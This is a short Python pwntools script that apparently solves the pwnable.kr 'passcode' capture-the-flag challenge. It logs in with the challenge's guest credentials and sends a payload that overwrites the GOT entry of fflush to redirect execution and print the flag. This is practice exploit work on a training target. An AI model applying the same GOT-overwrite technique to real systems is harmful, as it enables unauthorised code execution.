from pwn import *
from sh import rm


def clean_files():
    rm("-f", "passcode")


def main():
    server = ssh(user="passcode", host="pwnable.kr",
                 port=2222, password="guest")
    if not server.connected():
        return

    # Download the target binary file
    server.download_file("passcode")
    # Load ELF
    elf = ELF("./passcode")

    payload = b"A" * 96
    # overwrite `passcode1` with the got address of `fflush` function
    payload += p32(elf.got["fflush"], endian="little")
    # change the value of the got entry `fflush`
    payload += f"{0x080485d7}".encode("ascii")
    print(payload)

    proc = server.process(executable="./passcode")
    proc.sendline(payload)
    lines = proc.recvall().strip().split(b"\n")
    flag = lines[-2]
    print(flag)

    server.close()
    clean_files()


if __name__ == "__main__":
    main()
